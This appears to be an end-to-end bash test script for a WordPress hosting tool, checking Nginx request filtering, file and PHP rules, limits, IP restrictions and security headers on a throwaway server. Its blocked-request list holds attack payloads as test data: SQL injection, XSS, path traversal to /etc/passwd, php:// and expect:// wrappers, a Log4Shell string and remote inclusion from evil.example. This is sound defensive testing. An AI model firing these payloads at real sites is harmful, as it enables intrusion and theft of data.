#!/usr/bin/env bash
# Checks the request filter, file rules, limits and headers against a real Nginx.
# Run as root on a THROWAWAY server with awxops installed. It changes the test site's settings.
#   tests/e2e/nginx-rules.sh <domain>      (a WordPress site made with `awxops site create`)
set -u
site=${1:?usage: $0 <wordpress-domain>}
root=/var/www/$site/htdocs
fail=0 total=0

status() { curl -s -o /dev/null -w '%{http_code}' --max-time 20 -H "Host: $site" "$@"; }
check() { # check <expected regex> <name> <curl args...>
    local want=$1 name=$2 got; shift 2
    got=$(status "$@"); total=$((total + 1))
    [[ $got =~ ^($want)$ ]] || { echo "FAIL $name: got $got, expected $want"; fail=$((fail + 1)); }
}
header() { # header <name> <expected regex, empty = must be absent> <url>
    local got; total=$((total + 1))
    got=$(curl -s -D - -o /dev/null -H "Host: $site" "$3" | tr -d '\r' | grep -i "^$1:" | cut -d' ' -f2-)
    if [[ -z $2 ]]; then [[ -z $got ]]; else [[ $got =~ $2 ]]; fi ||
        { echo "FAIL $1 on $3: got '$got', expected '$2'"; fail=$((fail + 1)); }
}
b=http://127.0.0.1
# Old Nginx workers answer for a moment after a reload
update() { awxops site update "$site" "$@" >/dev/null || exit 1; sleep 1; }
files() { # the same file rules, with and without Basic Auth on WP Admin
    local p
    for p in site.db data.sqlite x.sqlite3 dump.mysql app.cfg my.pass my.pwd error_log wp.zip db.zip www.zip \
        backup-2026-01-02.tar.gz public_html.tgz shell.phtml shell.phar x.php5 x.php7 x.pht .env wp-config.php.bak \
        wp-content/updraft/b.zip wp-content/ai1wm-backups/b.wpress wp-content/backup-db/b.txt \
        wp-content/cache/x.php wp-content/upgrade/x.php wp-content/uploads/2026/x.php wp-includes/user.php \
        wp-includes/SimplePie/src/File.php wp-admin/includes/file.php wp-install.php \
        wp-admin/install.php wp-admin/setup-config.php; do
        check 403 "$1 file /$p" "$b/$p"
    done
}

update --waf=block --waf-skip=none --waf-skip-path=none --login-ip=off --csp=report \
    --csp-policy=default --cloudflare-only=off
mkdir -p "$root/wp-content/uploads/e2e" "$root/wp-content/cache/wp-rocket"
echo '<svg xmlns="http://www.w3.org/2000/svg"/>' >"$root/wp-content/uploads/e2e/a.svg"
echo '<p>x</p>' >"$root/wp-content/uploads/e2e/a.html"
echo 'x' >"$root/wp-content/uploads/e2e/a.jpg"
echo 'x' >"$root/wp-content/uploads/e2e/product-manuals.zip"
echo 'x' >"$root/wp-content/cache/wp-rocket/a.css"
chown -R --reference="$root/wp-content/uploads" "$root/wp-content/uploads/e2e" "$root/wp-content/cache"
mkdir -p "$root/.well-known/acme-challenge" && echo ok >"$root/.well-known/acme-challenge/t"
chmod -R a+rX "$root/.well-known"

files plain
awxops secure --wp-admin="$site" --user=e2e --pass="$(od -An -N12 -tx1 /dev/urandom | tr -d " \n")" >/dev/null; sleep 1
check 401 "Basic Auth on WP Admin" "$b/wp-admin/"
files auth
check '400|200' "admin-ajax without Basic Auth" "$b/wp-admin/admin-ajax.php"
awxops secure --wp-admin="$site" --off >/dev/null; sleep 1

blocked=(
    "/?id=1+union+select+1,2,3" "/?id=1%20UNION%20ALL%20SELECT%20null,null" "/?id=1/**/union/**/select/**/user_login/**/from/**/wp_users"
    "/?id=sleep(5)" "/?id=1+AND+benchmark(1000000,md5(1))" "/?x=1;waitfor+delay+'0:0:5'" "/?x=1+into+outfile+'/tmp/a'"
    "/?x=1'+or+1=1" "/?x=1%27%20OR%20%271%27=%271" "/?t=information_schema.tables"
    "/?q=<script>alert(1)</script>" "/?q=%3Cscript%3Ealert(1)" "/?q=%253Cscript%253E" "/?q=%3Cimg%20src=x%20onerror=alert(1)%3E"
    "/?u=javascript:alert(1)" "/?u=javascript%3Aalert(1)"
    "/?f=../../wp-config.php" "/?f=..%2f..%2fetc" "/?f=%252e%252e%252f" "/?f=a%00.php" "/?f=a%0d%0aSet-Cookie:x=1"
    "/?f=/etc/passwd" "/?f=%2Fetc%2Fshadow" "/?f=/proc/self/environ" "/?file=wp-config.php"
    "/?f=php://filter/convert.base64-encode/resource=index" "/?f=phar%3A%2F%2Fx" "/?f=expect://id" "/?c=eval(1)" "/?c=base64_decode(x)"
    "/?x=\${jndi:ldap://x}" "/?page=http://evil.example/shell.txt?" "/wp-content/plugins/x/y.php?abspath=http://evil.example/"
)
for u in "${blocked[@]}"; do check 403 "filter $u" --globoff "$b$u"; done
for ua in sqlmap/1.8 "Mozilla/5.0 Nikto/2.5" masscan/1.3 XRumer; do check 403 "scanner $ua" -A "$ua" "$b/"; done

allowed=(
    "/" "/?s=credit+union+select+committee" "/?s=how+to+drop+a+table" "/?s=sleep+(8+hours)" "/?s=script+writing" "/?s=javascript:+the+good+parts"
    "/?s=onions+=+good" "/?s=a+%3C+b" "/?s=o'reilly+and+sons" "/?utm_source=x&utm_campaign=spring%20sale"
    "/?redirect_to=https%3A%2F%2Fexample.com%2Fwp-admin%2F" "/?url=https://example.com/page.html?x=1"
    "/?response_type=code&client_id=abc&redirect_uri=https%3A%2F%2Fclaude.ai%2Fapi%2Fmcp%2Fauth_callback&code_challenge=x&state=eyJhIjoi"
    "/?wc-ajax=get_refreshed_fragments" "/?add-to-cart=1&quantity=2" "/?orderby=price&min_price=10&max_price=20"
    "/wp-json/" "/wp-json/wp/v2/posts?_fields=id,title&per_page=5" "/wp-json/oembed/1.0/embed?url=http%3A%2F%2F$site%2F" "/?rest_route=/"
    "/wp-login.php?redirect_to=http%3A%2F%2F$site%2Fwp-admin%2F&reauth=1"
    "/wp-includes/js/jquery/jquery.min.js" "/wp-content/uploads/e2e/a.jpg" "/wp-content/uploads/e2e/a.svg" "/wp-content/uploads/e2e/product-manuals.zip"
    "/wp-content/cache/wp-rocket/a.css" "/.well-known/acme-challenge/t" "/?p=1&preview=true"
)
for u in "${allowed[@]}"; do check '200|301|302|400|404' "allow $u" --globoff "$b$u"; done
check 200 "tinymce loader" "$b/wp-includes/js/tinymce/wp-tinymce.php"
check "400|401" "MCP request reaches WordPress" -X POST -H 'Content-Type: application/json' -d '{"jsonrpc":"2.0","method":"tools/list","id":1}' "$b/wp-json/wp/v2/posts"

# Batches of REST requests need a login
update --lock-batch-api=on
batch='{"requests":[{"method":"POST","path":"/wp/v2/posts"}]}'
# The request filter may already refuse the line break
for u in /wp-json/batch/v1 "/?rest_route=/batch/v1" "/?rest_route=/batch/v1%0a"; do
    want=401; [[ $u == *%0a ]] && want='401|403'
    check "$want" "batch without a login $u" -X POST -H 'Content-Type: application/json' -d "$batch" "$b$u"
done
update --lock-batch-api=off
check 207 "batch lock turned off" -X POST -H 'Content-Type: application/json' -d "$batch" "$b/wp-json/batch/v1"
update --lock-batch-api=on

# Exceptions and log-only mode
update --waf-skip=xss --waf-skip-path=/wp-json/my-plugin/
check 200 "skipped rule" --globoff "$b/?q=<script>"
check 403 "other rule in the same request as a skipped one" --globoff "$b/?q=<script>&f=/etc/passwd"
check 404 "skipped path" "$b/wp-json/my-plugin/x?f=/etc/passwd"
update --waf=log --waf-skip=none --waf-skip-path=none
check 200 "log-only mode" "$b/?f=/etc/passwd&password=hunter2"
sleep 1
total=$((total + 1))
grep -q "site=$site action=log rule=sysfile, \"GET /\"" /var/log/awxops/waf/waf.log || { echo "FAIL log line missing"; fail=$((fail + 1)); }
total=$((total + 1))
grep -q hunter2 /var/log/awxops/waf/waf.log && { echo "FAIL query string in the log"; fail=$((fail + 1)); }
update --waf=block

# Requests that need to be in the access log, and those that only fill it
mkdir -p "$root/css"; echo x >"$root/css/e2e.css"; chown -R --reference="$root/index.php" "$root/css"; chmod 750 "$root/css"
for u in /css/e2e.css "/js/e2e-module.js?q=1" /e2e-missing.png /e2e-dump.sql "/wp-includes/js/jquery/jquery.min.js?e2e=1"; do status "$b$u" >/dev/null; done
sleep 6
log=/var/www/$site/logs/access.log
for u in /css/e2e.css "/js/e2e-module.js?q=1" /e2e-missing.png /e2e-dump.sql; do
    total=$((total + 1)); grep -qF "GET $u " "$log" || { echo "FAIL $u is not in the access log"; fail=$((fail + 1)); }
done
total=$((total + 1)); grep -qF "jquery.min.js?e2e=1" "$log" && { echo "FAIL static file in the access log"; fail=$((fail + 1)); }
rm -rf "$root/css"
for f in awxops awxops-waf; do total=$((total + 1)); logrotate -d /etc/logrotate.d/$f 2>&1 | grep -qi '^error' && { echo "FAIL logrotate rejects $f"; fail=$((fail + 1)); }; done

# PHP files that WordPress doesn't expect visitors to open
update --php-allowlist=block --php-allow-path=none
mkdir -p "$root/wp-content/plugins/e2e"
for p in wp-xz.php e2e.php wp-content/plugins/e2e/a.php; do echo '<?php echo "ran";' >"$root/$p"; done
chown --reference="$root/wp-content/plugins" "$root"/{wp-xz,e2e}.php; chown -R --reference="$root/wp-content/plugins" "$root/wp-content/plugins/e2e"
chmod 640 "$root"/{wp-xz,e2e}.php "$root/wp-content/plugins/e2e/a.php"
for p in wp-xz.php e2e.php wp-content/plugins/e2e/a.php; do check 403 "unexpected /$p" "$b/$p"; done
check 404 "PHP file that doesn't exist" "$b/nothing.php"
for p in "" index.php wp-login.php wp-cron.php a-page/; do check '200|301|404' "expected /$p" "$b/$p"; done
check '400|200' "admin-ajax" "$b/wp-admin/admin-ajax.php"
update --php-allow-path=/e2e.php,/wp-content/plugins/e2e/
check 200 "allowed file" "$b/e2e.php"
check 200 "allowed folder" "$b/wp-content/plugins/e2e/a.php"
check 403 "still unexpected" "$b/wp-xz.php"
update --php-allowlist=log --php-allow-path=none
check 200 "log-only allowlist" "$b/wp-xz.php"
update --php-allowlist=block
rm -rf "$root"/{wp-xz,e2e}.php "$root/wp-content/plugins/e2e"

# Request size and access rules
head -c 200000 /dev/zero | tr '\0' a >/tmp/awx-e2e-body
check 413 "large login" --data-binary @/tmp/awx-e2e-body "$b/wp-login.php"
check 200 "normal login form" -d 'log=x&pwd=y' "$b/wp-login.php"
check '400|401' "admin-ajax keeps large bodies" --data-binary @/tmp/awx-e2e-body "$b/wp-admin/admin-ajax.php"
rm -f /tmp/awx-e2e-body
ip=$(hostname -I | awk '{print $1}')
update --login-ip=203.0.113.5
check 403 "login page from another address" "http://$ip/wp-login.php"
check 403 "WP Admin from another address" "http://$ip/wp-admin/"
check '400|200' "admin-ajax from another address" "http://$ip/wp-admin/admin-ajax.php"
check 200 "home page from another address" "http://$ip/"
update --login-ip=203.0.113.5,"$ip"
check 200 "login page from an allowed address" "http://$ip/wp-login.php"
update --login-ip=off --cloudflare-only=on
check 403 "visitor outside Cloudflare" "http://$ip/"
check 200 "ACME outside Cloudflare" "http://$ip/.well-known/acme-challenge/t"
check 200 "server itself with cloudflare-only" "$b/"
update --cloudflare-only=off

# Headers
for u in / /wp-login.php /wp-includes/js/jquery/jquery.min.js /wp-content/uploads/e2e/a.svg /wp-content/uploads/e2e/a.html /wp-json/; do
    header X-Content-Type-Options nosniff "$b$u"
    header X-Frame-Options SAMEORIGIN "$b$u"
done
header Content-Security-Policy sandbox "$b/wp-content/uploads/e2e/a.svg"
header Content-Security-Policy sandbox "$b/wp-content/uploads/e2e/a.html"
header Content-Disposition attachment "$b/wp-content/uploads/e2e/a.html"
header Content-Security-Policy-Report-Only "frame-ancestors 'self'" "$b/"
header Content-Security-Policy "" "$b/"
update --csp=enforce --csp-policy="default-src 'self' https:"
header Content-Security-Policy "^default-src 'self' https:$" "$b/"
header Content-Security-Policy-Report-Only "" "$b/"
update --csp=report --csp-policy=default

rm -rf "$root/wp-content/uploads/e2e" "$root/wp-content/cache/wp-rocket/a.css" "$root/.well-known/acme-challenge/t"
echo "$((total - fail)) of $total checks passed"
[[ $fail == 0 ]]
